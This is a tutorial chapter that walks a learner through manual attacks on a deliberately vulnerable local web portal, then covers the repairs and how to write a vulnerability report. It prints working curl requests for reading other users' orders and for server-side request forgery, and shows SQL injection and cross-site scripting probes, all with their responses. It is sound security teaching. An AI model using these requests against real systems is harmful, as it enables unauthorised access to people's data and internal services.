# The portal by hand

ZAP found three of the six planted flaws in Chapter 23. The official
templates of Nuclei found none. The fourth flaw, the forgotten copy of
the settings, came out with our own word list for ffuf and our own rule
for Nuclei. No tool found the last two. They need a person with a
browser and one good question. This page is that person's walk. You send every request yourself, you keep
the proof, and at the end you repair the portal and let a marker check
your work.

Everything runs on 127.0.0.1. The portal is vulnerable on purpose. Do
not run it on a server, and do not point these commands at anything you
do not own.

## Start the portal

In one terminal:

```text
$ python3 -m yard.portal
portal on http://127.0.0.1:8088  inner service on 8089
Vulnerable on purpose. Stop it with Ctrl+C.
```

Work in a second terminal. The accounts are `mara` / `tulip-41` and
`nils` / `anchor-77`. Nobody and nothing here is real.

## Sign in and keep the cookie

A browser keeps your session in a cookie. With `curl` you keep it in a
file. Sign in as Nils, and store the cookie in `nils.txt`:

```text
$ curl -s -c nils.txt -d 'name=nils&password=anchor-77' \
    http://127.0.0.1:8088/login
... <h1>Welcome</h1><p>Signed in as nils.</p> ...
```

Now send the cookie back, and the portal knows you:

```text
$ curl -s -b nils.txt http://127.0.0.1:8088/orders
... <a href='/api/orders/1002'>Order 1002</a> ...
```

Nils sees one order, 1002. Sign in as Mara in the same way, into
`mara.txt`, and her list shows 1001 and 1003. A visitor with no cookie
is refused:

```text
$ curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8088/orders
401
```

So the portal checks **who you are**. Keep reading to see what it does
not check.

## Read your own order, then another person's

Open an order through the address that the list links to. Nils opens his
own:

```text
$ curl -s -b nils.txt http://127.0.0.1:8088/api/orders/1002
{"customer": "nils", "item": "Tea pot", "address": "Mill Lane 9"}
```

Do the honest thing first, so that you know the request works. Then
change one thing, and nothing else: the number. Nils asks for 1001,
which belongs to Mara:

```text
$ curl -s -b nils.txt http://127.0.0.1:8088/api/orders/1001
{"customer": "mara", "item": "Blue mug", "address": "Harbour Street 4"}
```

The status is 200, and the body holds Mara's address. Keep this answer,
with the request beside it, as your proof:

```text
$ curl -s -b nils.txt -D - http://127.0.0.1:8088/api/orders/1001 \
    > evidence-orders.txt
```

Try the other direction, so that nobody can say it was one odd account:
Mara asks for Nils's 1002, and it comes back too. Then stop. Two records
prove it, and the portal has a third you did not need. You do not read
the rest. The rule "a person sees only their own orders" lives in the
owner's head, and no scanner can read it there. You asked, and the
portal answered honestly: it checks the cookie, and then it forgets to
check whose order this is.

## Reach the service behind the portal

The portal has a page that fetches another address for you, to show a
preview. Signed in as Nils, ask it for the portal's own help page, and
it works:

```text
$ curl -s -b nils.txt \
    'http://127.0.0.1:8088/api/preview?url=http://127.0.0.1:8088/help'
{"preview": "... <h1>Help</h1> ..."}
```

Now point the same page at the inner service on port 8089. From your own
machine that service is just there, but the question is what the
**portal** will fetch on your behalf:

```text
$ curl -s -b nils.txt \
    'http://127.0.0.1:8088/api/preview?url=http://127.0.0.1:8089/'
{"preview": "inner service: payment key is practice-key-0042\n"}
```

The portal reached a service that you were not meant to reach, and
handed you what it said. This is one record. The inner service answers
the same thing every time, so a second identical request adds nothing.
Stop here. Write down the request and the key you got, and move on.

## What did you find? Fill this in

Six flaws are planted. ZAP found the first three. Our own word list and
our own rule found the fourth. The last two are the ones above. Before
you read the hints, write down for each one the single request that
proves it.

| # | Flaw | Your proof (one request) |
|---|---|---|
| 1 | A search word is shown back without escaping | |
| 2 | The login glues your text into its database query | |
| 3 | The session cookie can be read by a script | |
| 4 | A forgotten copy of the settings, with a password | |
| 5 | One signed-in person reads another person's orders | |
| 6 | The preview page fetches an address you choose | |

There is also a seventh weakness, and we did not plant it as a task: the
portal keeps its passwords as plain text. Anybody who gets a copy of the
table has every password at once. You see it in the code and not from
outside. It belongs in your report. The marker does not mark it, and it
accepts plain text and hashes.

<details><summary>Hint for 4</summary>

Ask the portal for `/robots.txt`. It names a folder it would rather you
did not visit. Look in that folder for a file whose name ends in `.bak`.

</details>

<details><summary>Hint for 2</summary>

Put a single quotation mark in the name field and watch the answer:
`curl -s -d "name='&password=x" http://127.0.0.1:8088/login`. An error
from the database means your text reached the query. Then the name
`mara' --` opens Mara's account with no password.

</details>

<details><summary>Hint for 1 and 3</summary>

For 1, search for `<b>hi</b>` and read the page source: the tags arrive
whole. For 3, look at the `Set-Cookie` line when you sign in. A cookie
without `HttpOnly` can be read by a script on the page.

</details>

## The repairs

Each flaw has a plain repair. None of them is long.

1. **Search.** Escape the word before you put it in the page, with
   `html.escape`, as the `/help` page already does.
2. **Login.** Send the name and password beside the query, not inside
   it: `execute("... where name=? and password=?", (name, password))`.
   Doubling every single quotation mark is also correct in SQLite, if you
   do it in every field. It is easy to forget one field, so we prefer the
   first way.
3. **Cookie.** Add `HttpOnly` to the `Set-Cookie` line, and `SameSite`
   too.
4. **Settings.** Do not serve the backup file at all. Removing it from
   `robots.txt` only hides the sign that points to it.
5. **Orders.** After you load the order, check that its customer is the
   signed-in user, and answer 404 if not.
6. **Preview.** Allow only the address and the port of the portal, for
   example with `parts.port == PORT`, and check before you fetch. A list
   of "lab ports" that includes the inner service is the flaw, not the
   repair.

## Mark your repair

There is no answer file for this one. You repair a copy and let a marker
decide.

```text
$ mkdir -p work
$ cp yard/portal.py work/portal.py
$ python3 -m yard.test_portal
```

The marker starts your copy on two free ports, uses it as an honest
person would, attacks it the way you did above, and stops it again. It
reads your copy with these two ports in the place of 8088 and 8089, so
`PORT`, the plain number 8088 and the address of the server all work in
a comparison. Your file stays as it is. Keep the function `start`, and
keep the accounts in the database in `Portal.db`. On
the untouched portal it reports every attack as a flaw still open:

```text
Honest use
  ok    mara and nils sign in, and see their own list
  ...
Attacks
  FAIL  nobody reads the order of another person
        mara read order 1002
  ...
Honest use: 4 of 5. Flaws closed: 0 of 6.
```

Repair `work/portal.py` until it reads:

```text
Honest use: 5 of 5. Flaws closed: 6 of 6.
```

The marker is strict on purpose. Each of these half repairs still fails
one line, so that you see which:

- a search page that removes the word `<script>` but lets `<img ...>`
  through
- a login that removes quotation marks and then refuses the real
  colleague `o'neil`, or one that doubles them in the name and forgets
  the password
- a login that compares with `LIKE`, so that the password `%` fits
  everybody
- a copy of the settings that one signed-in person can still read
- an order that is refused, while the answer still names its owner
- a preview that fetches the inner service and only hides the answer, or
  one that is now open to every other host

A full score means that these attacks fail. It does not prove that the
portal is safe. Reading `yard/test_portal.py` shows you every flaw in
full, so try the repairs first.

## Write it down: a sample report

The marker checks your code. It cannot check your report. This is a
short report for one flaw. **It is an example that we wrote for this
book. The company and its people are invented.**

> **Any employee can read the orders of all other employees**
>
> **Permission.** The owner of the portal allowed this test in writing,
> on a practice copy on 127.0.0.1, with the two accounts `mara` and
> `nils`.
>
> **Severity: high.** The attacker needs one ordinary account and a
> browser. The names and addresses of the customers are lost. Nothing
> can be changed in this way.
>
> **How to repeat it.**
>
> 1. Sign in as `nils`. His list shows one order, 1002.
> 2. With the same session, open `/api/orders/1001`.
> 3. The answer has the status 200 and this body: `{"customer": "mara",
>    "item": "Blue mug", "address": "Harbour Street 4"}`.
>
> The other direction works too: `mara` can read 1002. A visitor
> without an account gets the status 401. We read two orders and then
> stopped.
>
> **Cause.** The function `order` checks that somebody is signed in. It
> does not check whose order it is.
>
> **Repair.** Compare the customer of the order with the signed-in user,
> and answer 404 if they differ. Test it again with both accounts, and
> check that each person can still open their own orders.
>
> **What we do not know.** The portal keeps no log of these requests, so
> we cannot say whether somebody has used this before. We did not test
> other pages with numbers in the address.

Now write one for another flaw, with the [template](../missions/REPORT.md).

## Let another person judge it

Give your report to somebody who did not see your test. They answer
these eight questions with yes or no:

1. Does the first sentence say who can do what to whom?
2. Does the report say who allowed the test, and on which system?
3. Can you repeat the test from the report alone, without a question to
   the writer?
4. Is there a proof, with the request and the answer?
5. Does the severity have a reason that you can follow?
6. Does the report keep apart what was seen and what is a guess?
7. Does the repair remove the cause, and does the report say how to test
   it?
8. Does the report say what was not tested, and is it free of data that
   the reader does not need?

Eight times yes is a good report. For each no, ask the person which
sentence was missing, and write that sentence.

[The yard](README.md) · [The path](../PATH.md)
